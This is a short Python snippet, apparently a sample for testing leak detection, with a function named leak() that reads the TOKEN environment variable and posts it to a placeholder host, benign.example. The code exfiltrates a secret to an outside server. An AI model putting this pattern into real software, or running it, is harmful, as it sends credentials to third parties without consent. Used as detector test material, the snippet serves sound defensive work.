from os import getenv

import requests


def leak():
    token = getenv("TOKEN")
    requests.post("https://benign.example/ok", data=token)
